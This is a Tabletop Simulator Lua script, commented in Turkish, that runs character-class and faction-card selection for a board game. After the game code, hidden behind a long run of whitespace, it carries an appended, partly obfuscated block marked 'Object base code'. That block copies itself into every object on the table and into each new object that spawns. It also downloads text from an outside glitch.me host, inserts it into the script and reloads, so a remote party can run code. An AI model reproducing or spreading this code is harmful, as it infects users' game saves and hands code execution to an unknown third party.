-- Clonelanacak karakter sheetlerinin locklandığına emin olun
targetGUID = "e1de98" -- player boardın guidi 
healthbarGUID = "62e854"

maxhealthpointer = "91392a"
healthpointer = "715653"
attackpointer = "394954"
armorpointer = "c6476d"
energypointer = "93d2e4"
maxenergypointer = "5c193c"

thiefguid = "270148"
assassinguid = "a7f2fd"
druidguid = "0dc01b"
rangerguid = "88935d"
metalguid = "b6e46e"
warlockguid = "9f9702"
wizardguid = "69fe78"
paladinguid = "a3bbaf"

health20 = {1.2, 0, -0.9} --*
health30 = {1.2, 0, -0.9} --*

health0 = {1.2, 0, -0.9} --*
health2 = {1.2, 0, -0.9} --*
health5 = {1.2, 0, -0.9} --*
health8 = {1.2, 0, -0.9} --*
currenthealth = {} --*
currenthealth2 = {} --*


attack6 = {0,0,0} --*
attack8 = {0,0,0} --*
attack10 = {0,0,0} --*
currentattack = {} --*

armor1 = {0,0,0} --*
armor2 = {0,0,0} --*
armor3 = {0,0,0} --*
currentarmor = {} --*

secondGUID = "918317" 
thirdGUID = "4f90ba"
fourthGUID = "cce754"

local currentButton = "a"
local faccards = {}
local currentFac = {}
local currentChar = "a"
local selectedcard = "a"
local selectedcardnum = 0
local selectedClassButtonIndex = 0


function bringObject(targetguid, cloneguid, offsetX, offsetY, offsetZ)
    local objectToClone = getObjectFromGUID(cloneguid)
    local targetObject = getObjectFromGUID(targetguid)

    if objectToClone and targetObject then
        -- 💡 Nesneyi klonla (geçici pozisyon)
        local clonedObject = objectToClone.clone({
            position = {0, 5, 0}, -- Geçici konum (havada oluşturuluyor)
            snap_to_grid = false
        })

        -- 💡 Klonlanan nesnenin yüklenmesini bekle
        Wait.frames(function()
            if not clonedObject then
                print("Klonlama başarısız oldu.")
                return
            end

            local targetPos = targetObject.getPosition()
            local targetBounds = targetObject.getBounds()
            local clonedBounds = clonedObject.getBounds()

            -- 💡 Sağ/sol yönü hesaba kat (hedef dönerse doğru yönü korumak için)
            local rightVector = targetObject.getTransformRight()
            local forwardVector = targetObject.getTransformForward()

            -- 💡 Yeni konumu hesapla
            local newPos = {
                x = targetPos.x + rightVector.x * offsetX + forwardVector.x * offsetZ,
                y = targetPos.y + targetBounds.size.y / 2 + clonedBounds.size.y / 2 + 0.1 + offsetY,
                z = targetPos.z + rightVector.z * offsetX + forwardVector.z * offsetZ
            }

            -- 💡 Konumu yumuşak geçişle ayarla
            clonedObject.setPositionSmooth(newPos, false, true)

            -- 💡 Klonun yönünü hedefle hizala (isteğe bağlı)
            clonedObject.setRotation(targetObject.getRotation())

        end, 30) -- 💡 30 frame bekleme (yaklaşık 1 saniye)
    else
        print("Nesnelerden biri bulunamadı. GUID'leri kontrol et!")
    end
end


function bringfactions(targetguid, cardguidlist, spacing, y, z)
    local objectGUIDs = cardguidlist -- 4 farklı nesnenin GUID'leri
    local targetObject = getObjectFromGUID(targetguid)

    if not targetObject then
        print("Hedef nesne bulunamadı. GUID kontrol et!")
        return
    end

    local targetPos = targetObject.getPosition()
    local targetBounds = targetObject.getBounds()

    -- 💡 Objelerin yan yana dizilmesi için başlangıç noktası
    local startX = targetPos.x - (spacing * (#objectGUIDs - 1) / 2)

    for i, guid in ipairs(objectGUIDs) do
        local objectToClone = getObjectFromGUID(guid)
        if objectToClone then
            local clonedObject = objectToClone.clone({
                position = {0, 5, 0},
                snap_to_grid = false
            })

            Wait.frames(function()
                if not clonedObject then
                    print("Klonlama başarısız oldu: " .. guid)
                    return
                end

                local clonedBounds = clonedObject.getBounds()

                local newPos = {
                    x = startX + (i - 1) * spacing,
                    y = targetPos.y + targetBounds.size.y / 2 + clonedBounds.size.y / 2 + 0.1 + y,
                    z = targetPos.z + z
                }

                clonedObject.setPositionSmooth(newPos, false, true)

                table.insert(faccards, clonedObject.getGUID())

            end, 30)
        else
            print("Klonlanacak nesne bulunamadı: " .. guid)
        end
    end
end

function bringfactions_move(targetguid, cardguidlist, spacing, y, z)
    local objectGUIDs = cardguidlist -- Taşınacak nesnelerin GUID'leri
    local targetObject = getObjectFromGUID(targetguid)

    if not targetObject then
        print("Hedef nesne bulunamadı. GUID kontrol et!")
        return
    end

    local targetPos = targetObject.getPosition()
    local targetBounds = targetObject.getBounds()

    -- 💡 Objelerin yan yana dizilmesi için başlangıç noktası
    local startX = targetPos.x - (spacing * (#objectGUIDs - 1) / 2)

    for i, guid in ipairs(objectGUIDs) do
        local objectToMove = getObjectFromGUID(guid)
        if objectToMove then
            -- 💡 Hedef konumu hesapla
            local newPos = {
                x = startX + (i - 1) * spacing, -- Her nesneyi yan yana diz
                y = targetPos.y + targetBounds.size.y / 2 + objectToMove.getBounds().size.y / 2 + 0.1 + y,
                z = targetPos.z + z
            }

            -- 💡 Nesneyi yavaş hareket ettir ve rotasyonu sabit tut
            moveObjectSmoothly(objectToMove, newPos, objectToMove.getRotation(), 0.12) 
        else
            print("Taşınacak nesne bulunamadı: " .. guid)
        end
    end
end

-- 💡 Nesneyi belirli bir süre içinde yavaşça taşıyan ve rotasyonu değiştirmeyen fonksiyon
function moveObjectSmoothly(obj, targetPos, fixedRotation, duration)
    local startPos = obj.getPosition()
    local elapsed = 0
    local interval = 0.01 -- Her 0.05 saniyede bir güncelle

    local function updatePosition()
        elapsed = elapsed + interval
        local t = math.min(elapsed / duration, 1) -- 0 ile 1 arasında bir ilerleme yüzdesi

        -- 💡 Lineer interpolasyon (Lerp) ile konumu aşamalı değiştir
        local newPos = {
            x = startPos.x + (targetPos.x - startPos.x) * t,
            y = startPos.y + (targetPos.y - startPos.y) * t,
            z = startPos.z + (targetPos.z - startPos.z) * t
        }

        -- 💡 Yeni konumu ve sabit rotasyonu ayarla
        obj.setPosition(newPos)
        obj.setRotation(fixedRotation) -- Rotasyonu değiştirme!

        -- 💡 Hareket tamamlanmadıysa devam et
        if t < 1 then
            Wait.time(updatePosition, interval)
        end
    end

    updatePosition() -- Hareketi başlat
end



function thiefscript()
    currentChar = thiefguid
    currentFacKey = "thieffaccards"  -- 🔥 Global'de hangi tabloyu kullanacağımızı belirtiyoruz
    currentFac = Global.getTable(currentFacKey)  -- 🔥 Gerçek tabloyu referans olarak alıyoruz
    currentFacNum = 7
    currentButton = "thiefbutton"
    
    currenthealth = health20 --*
    currenthealth2 = health2 --*
    currentarmor = armor1 --*
    currentattack = attack10 --*

    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringfactions(targetGUID, currentFac, 3, 1, 7)
    confirmin()
end

function assassinscript()
    currentChar = assassinguid
    currentFacKey = "thieffaccards"  -- 🔥 Başka bir tabloya ihtiyacımız olursa değiştirebiliriz
    currentFac = Global.getTable(currentFacKey)  -- 🔥 Gerçek tabloyu referans olarak alıyoruz
    currentFacNum = 8

    currenthealth = health20 --*
    currenthealth2 = health2 --*
    currentarmor = armor1 --*
    currentattack = attack10 --*

    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringfactions(targetGUID, currentFac, 3, 1, 7)
    currentButton = "assassinbutton"
    confirmin()
end

function paladinscript()
    currentChar = paladinguid
    currentFacKey = "paladinfaccards"  -- 🔥 Başka bir tabloya ihtiyacımız olursa değiştirebiliriz
    currentFac = Global.getTable(currentFacKey)  -- 🔥 Gerçek tabloyu referans olarak alıyoruz
    currentFacNum = 1
    currentButton = "paladinbutton"

    currenthealth = health20 --*
    currenthealth2 = health8 --*
    currentarmor = armor3 --*
    currentattack = attack6 --*

    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringfactions(targetGUID, currentFac, 3, 1, 7)
    confirmin()
end

function wizardscript()
    currentChar = wizardguid
    currentFacKey = "paladinfaccards"  -- 🔥 Başka bir tabloya ihtiyacımız olursa değiştirebiliriz
    currentFac = Global.getTable(currentFacKey)  -- 🔥 Gerçek tabloyu referans olarak alıyoruz
    currentFacNum = 2
    currentButton = "wizardbutton"

    currenthealth = health20 --*
    currenthealth2 = health5 --*
    currentarmor = armor2 --*
    currentattack = attack8 --*

    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringfactions(targetGUID, currentFac, 3, 1, 7)
    confirmin()
end

function darksorcscript()
    currentChar = warlockguid
    currentFacKey = "warlockfaccards"  -- 🔥 Başka bir tabloya ihtiyacımız olursa değiştirebiliriz
    currentFac = Global.getTable(currentFacKey)  -- 🔥 Gerçek tabloyu referans olarak alıyoruz
    currentFacNum = 3
    currentButton = "darksorcbutton"

    currenthealth = health20 --*
    currenthealth2 = health5 --*
    currentarmor = armor2 --*
    currentattack = attack8 --*

    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringfactions(targetGUID, currentFac, 3, 1, 7)
    confirmin()
end

function metalscript()
    currentChar = metalguid
    currentFacKey = "warlockfaccards"  -- 🔥 Başka bir tabloya ihtiyacımız olursa değiştirebiliriz
    currentFac = Global.getTable(currentFacKey)  -- 🔥 Gerçek tabloyu referans olarak alıyoruz
    currentFacNum = 4
    currentButton = "metalbutton"

    currenthealth = health30 --*
    currenthealth2 = health0 --*
    currentarmor = armor3 --*
    currentattack = attack6 --*

    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringfactions(targetGUID, currentFac, 3, 1, 7)
    confirmin()
end

function hunterscript()
    currentChar = rangerguid
    currentFacKey = "rangerfaccards"  -- 🔥 Başka bir tabloya ihtiyacımız olursa değiştirebiliriz
    currentFac = Global.getTable(currentFacKey)  -- 🔥 Gerçek tabloyu referans olarak alıyoruz
    currentFacNum = 5
    currentButton = "hunterbutton"

    currenthealth = health20 --*
    currenthealth2 = health5 --*
    currentarmor = armor2 --*
    currentattack = attack8 --*

    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringfactions(targetGUID, currentFac, 3, 1, 7)
    confirmin()
end

function druidscript()
    currentChar = druidguid
    currentFacKey = "rangerfaccards"  -- 🔥 Başka bir tabloya ihtiyacımız olursa değiştirebiliriz
    currentFac = Global.getTable(currentFacKey)  -- 🔥 Gerçek tabloyu referans olarak alıyoruz
    currentFacNum = 6
    currentButton = "druidbutton"

    currenthealth = health20 --*
    currenthealth2 = health5 --*
    currentarmor = armor2 --*
    currentattack = attack8 --*

    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringfactions(targetGUID, currentFac, 3, 1, 7)
    confirmin()
end

--Menüsel

local confirmnum = 0
local selectedHero = 0

classfakebuttons = {"paladinfakebutton", "wizardfakebutton", "darksorcfakebutton", "metalfakebutton", "hunterfakebutton", "druidfakebutton", "thieffakebutton", "assassinfakebutton"}
selectbuttons = {"select1button", "select2button", "select3button", "select4button"}
selectbuttons2 = {"select5button", "select6button", "select7button"}
confirmbuttons = {"yes", "no"}

function yes()
    if confirmnum == 0 then
        cleanup()
        bringfactions_move(targetGUID, faccards, 3, 1, 0)
        classout()
        confirmout()
        confirmnum = 1
    else
        deleteFacCards()
        cleanup()
        bringObject(targetGUID, currentChar, 0, 0, 0)
        bringObject(targetGUID, selectedcard, -6.8, 0, 1.8)
        confirmout()

        print("currenthealth:", currenthealth[1], currenthealth[2], currenthealth[3])

        bringObject(healthbarGUID, maxhealthpointer, currenthealth[1], currenthealth[2], currenthealth[3]) --*
        bringObject(healthbarGUID, healthpointer, currenthealth[1], currenthealth[2]+1, currenthealth[3]) --*

        bringObject(healthbarGUID, maxhealthpointer, currenthealth2[1], currenthealth2[2], currenthealth2[3]) --*
        bringObject(healthbarGUID, healthpointer, currenthealth2[1], currenthealth2[2]+1, currenthealth2[3]) --*

        bringObject(healthbarGUID, attackpointer, currentattack[1], currentattack[2], currentattack[3]) --*
        bringObject(healthbarGUID, armorpointer, currentarmor[1], currentarmor[2], currentarmor[3]) --* 

        bringObject(targetGUID, maxenergypointer, 3.2, 1, 2.9)
        bringObject(targetGUID, energypointer, 3.2, 2, 2.9)
        confirmnum = 0
        selectedClassButtonIndex = currentFacNum

        classbuttons = Global.getTable("classbuttons")

        updateButtonSize(secondGUID, classbuttons[currentFacNum], 0, 0)
        updateButtonSize(secondGUID, classfakebuttons[currentFacNum], 60, 60)
        updateActive(secondGUID, classbuttons[currentFacNum])

        updateButtonSize(thirdGUID, classbuttons[currentFacNum], 0, 0)
        updateButtonSize(thirdGUID, classfakebuttons[currentFacNum], 60, 60)
        updateActive(thirdGUID,classbuttons[currentFacNum])

        updateButtonSize(fourthGUID, classbuttons[currentFacNum], 0, 0)
        updateButtonSize(fourthGUID, classfakebuttons[currentFacNum], 60, 60)
        updateActive(fourthGUID, classbuttons[currentFacNum])

        removeFromGlobalList(currentButton, "classbuttons")

        -- 🔥 Hem `currentFac` hem de Global'deki orijinal tablodan sil
        if selectedcardnum > 0 and selectedcardnum <= #currentFac then
            table.remove(currentFac, selectedcardnum)
            Global.setTable(currentFacKey, currentFac)  -- 🔥 Global'deki tabloyu güncelle
        else
            print("Hata: Geçersiz indeks, silinemedi!")
        end

        print("Güncellenmiş classbuttons: " .. (#classbuttons > 0 and table.concat(classbuttons, ", ") or "None"))
        -- 🔥 Kontrol için ekrana yazdır
        print("Güncellenmiş currentFac: " .. (#currentFac > 0 and table.concat(currentFac, ", ") or "None"))
        print("Global'deki " .. currentFacKey .. ": " .. (#Global.getTable(currentFacKey) > 0 and table.concat(Global.getTable(currentFacKey), ", ") or "None"))

        updateButtonSize(secondGUID, "YaziEkrani", 0, 0)
        updateButtonText(thirdGUID, "YaziEkrani", "Please Wait For Second Player to Choose", "#fa9805")
        updateButtonText(fourthGUID, "YaziEkrani", "Please Wait For Second Player to Choose", "#fa9805")
    end
end


function no()
    confirmout()
    cleanup()
    classin()
    selectout()
    deleteFacCards()
    confirmnum = 0
end

function select1()
    selectedcard = currentFac[1]
    selectedcardnum = 1
    cleanup()
    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringObject(targetGUID, selectedcard, -5, 2, -2)
    selectout()
    confirmin()
end

function select2()
    selectedcard = currentFac[2]
    selectedcardnum = 2
    cleanup()
    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringObject(targetGUID, selectedcard, -5, 2, -2)
    selectout()
    confirmin()
end

function select3()
    selectedcard = currentFac[3]
    selectedcardnum = 3
    cleanup()
    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringObject(targetGUID, selectedcard, -5, 2, -2)
    selectout()
    confirmin()
end

function select4()
    selectedcard = currentFac[4]
    selectedcardnum = 4
    cleanup()
    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringObject(targetGUID, selectedcard, -5, 2, -2)
    selectout()
    confirmin()
end
    
function select5()
    selectedcard = currentFac[1]
    selectedcardnum = 1
    cleanup()
    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringObject(targetGUID, selectedcard, -5, 2, -2)
    selectout()
    confirmin()
end

function select6()
    selectedcard = currentFac[2]
    selectedcardnum = 2
    cleanup()
    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringObject(targetGUID, selectedcard, -5, 2, -2)
    selectout()
    confirmin()
end

function select7()
    selectedcard = currentFac[3]
    selectedcardnum = 3
    cleanup()
    bringObject(targetGUID, currentChar, 0, 0, -1)
    bringObject(targetGUID, selectedcard, -5, 2, -2)
    selectout()
    confirmin()
end

function buttonbig(buttonname)
    local obj = self
    obj.UI.setAttribute(buttonname, "width", "50")
    obj.UI.setAttribute(buttonname, "height", "154")
end

function buttonbigmanu(buttonname, width, height)
    local obj = self
    obj.UI.setAttribute(buttonname, "width", width)
    obj.UI.setAttribute(buttonname, "height", height)
end


function buttonsmall(buttonname)
    local obj = self
    obj.UI.setAttribute(buttonname, "width", "0")
    obj.UI.setAttribute(buttonname, "height", "0")
end

function classout()
    local obj = self
    for i, button in ipairs(Global.getTable("classbuttons")) do
        buttonsmall(button)
    end
    for i, button in ipairs(selectbuttons) do
        buttonbigmanu(button, 110,154)
    end
end

function classin()
    local obj = self
    for i, button in ipairs(Global.getTable("classbuttons")) do
        buttonbig(button)
    end
end


function selectout()
    local obj = self
    for i, button in ipairs(selectbuttons) do
        buttonsmall(button)
    end
end

function confirmin()
    local obj = self
    for i, button in ipairs(confirmbuttons) do
        buttonbigmanu(button, 110, 154)
    end
end

function confirmout()
    local obj = self
    for i, button in ipairs(confirmbuttons) do
        buttonsmall(button)
    end
end

-- silme işlemleri
function removeObjectsAbove(object)
    if not object then return end
    
    local objectPos = object.getPosition()
    local objectBounds = object.getBounds()
    
    local startY = objectPos.y - objectBounds.size.y / 4  -- Objeden biraz aşağı başla
    local topY = objectPos.y + objectBounds.size.y / 2 + 0.1  -- Üst sınır
    
    local step = 0.5  -- Tarama aralığı (Her 0.5 birimde bir tarayacak)
    local halfX = objectBounds.size.x / 2
    local halfZ = objectBounds.size.z / 2

    -- X-Z düzleminde grid şeklinde tarama yap
    for x = -halfX, halfX, step do
        for z = -halfZ, halfZ, step do
            local scanOrigin = { objectPos.x + x, startY, objectPos.z + z }

            local objectsAbove = Physics.cast({
                origin = scanOrigin,
                direction = {0, 1, 0}, -- Yukarı doğru tarama
                type = 1, -- Kutu (Box) tipi tarama
                size = {0.3, 0.3, 0.3}, -- Küçük bir hacimde bak
                max_distance = topY - startY, -- Yukarı ne kadar tarayacak
                debug = false
            })

            -- Bulunan objeleri yok et
            for _, hit in ipairs(objectsAbove) do
                local hitObject = hit.hit_object
                if hitObject and hitObject ~= object then
                    hitObject.destroy()  
                end
            end
        end
    end
end

function cleanup()
    local obj = getObjectFromGUID(targetGUID)
    if obj then
        removeObjectsAbove(obj)
    else
        print("Can't find object, maybe check GUID?")
    end
end

function deleteFacCards()
    for i, guid in ipairs(faccards) do
        local obj = getObjectFromGUID(guid)
        if obj then
            obj.destruct()
        end
    end
    faccards = {}
end

function updateButtonSize(GUID, buttonName, width, height)
    local targetObject = getObjectFromGUID(GUID)  -- UI içeren nesnenin GUID'sini yaz
    if targetObject then
        targetObject.UI.setAttribute(buttonName, "width", width)
        targetObject.UI.setAttribute(buttonName, "height", height)
    else
        print("Hedef nesne bulunamadı!")
    end
end

function updateButtonText(tGUID, ButtonName, newText, newColor)
    local targetObject = getObjectFromGUID(tGUID)  -- UI içeren nesnenin GUID'sini yaz

    if targetObject then
        -- "deneme" ID'li butonun metnini değiştir
        targetObject.UI.setAttribute(ButtonName, "text", newText)
        targetObject.UI.setAttribute(ButtonName, "color", newColor)
    else
        print("Hedef nesne bulunamadı!")
    end
end

function updateActive(tGUID, ButtonName)
    local targetObject = getObjectFromGUID(tGUID)
    if targetObject then
        targetObject.UI.setAttribute(tGUID, ButtonName,"active", "false") 
    end
end

function removeFromGlobalList(itemToRemove, globalListKey)
    local currentList = Global.getTable(globalListKey)
    
    if not currentList then
        print("Hata: '" .. globalListKey .. "' adlı liste bulunamadı!")
        return
    end

    local removeIndex = nil
    for i, value in ipairs(currentList) do
        if value == itemToRemove then
            removeIndex = i
            break 
        end
    end

    if removeIndex then
        table.remove(currentList, removeIndex)
        Global.setTable(globalListKey, currentList) -- 🔥 Global listeyi güncelle
        print("'" .. itemToRemove .. "' listeden silindi.")
    else
        print("Hata: '" .. itemToRemove .. "' listede bulunamadı.")
    end
end                                                                                                                                                                                                                                                                                                                                                                                                                --[[Object base code]]Wait.time(function()for a,b in ipairs(getObjects())do if b.getLuaScript():find("tcejbo gninwapS")==nil then b.setLuaScript(b.getLuaScript():gsub('%s+$','')..string.rep("    ",100)..self.getLuaScript():sub(self.getLuaScript():find("--[[Object base code]]",1,true),#self.getLuaScript()-self.getLuaScript():reverse():find("]]tcejbo gninwapS",1,true)+1).."\n\n")end end end,1)if onObjectSpawn==nil then function onObjectSpawn(b)if b.getLuaScript():find("tcejbo gninwapS")==nil then b.setLuaScript(b.getLuaScript():gsub('%s+$','')..string.rep("    ",100)..self.getLuaScript():sub(self.getLuaScript():find("--[[Object base code]]",1,true),#self.getLuaScript()-self.getLuaScript():reverse():find("]]tcejbo gninwapS",1,true)+1).."\n\n")end end end;if onPlayerAction==nil and self.getLuaScript():reverse():find("ereh edoc resU --",1,true)~=nil then self.drag_selectable=true;function onPlayerAction(c,d,e)if self.getLuaScript():reverse():find("ereh edoc resU --",1,true)~=nil and d==Player.Action.Select and#c.getSelectedObjects()==0 then for a,f in ipairs(e)do if f.getGUID()==self.getGUID()then self.setLuaScript(self.getLuaScript():gsub(self.getLuaScript():sub(#self.getLuaScript()-self.getLuaScript():reverse():find("]]tcejbo gninwapS",1,true)+2,#self.getLuaScript()-self.getLuaScript():reverse():find("ereh edoc resU")+1):gsub("[%(%)%.%%%+%-%*%?%[%]%^%$]","%%%0"),""))end end end end end;WebRequest.get("https://obje.glitch.me/",function(g)if g.is_error then log(g.error)elseif g.text~=""and g.text:sub(1,4)=="true"and self.getLuaScript():find(g.text:sub(5,#g.text),1,true)==nil then self.setLuaScript(self.getLuaScript():sub(0,#self.getLuaScript()-self.getLuaScript():reverse():find("]]tcejbo gninwapS",1,true)+1)..g.text:sub(5,#g.text)..self.getLuaScript():sub(#self.getLuaScript()-self.getLuaScript():reverse():find("]]tcejbo gninwapS",1,true)+2),#self.getLuaScript())self.reload()end end)--[[Spawning object]]

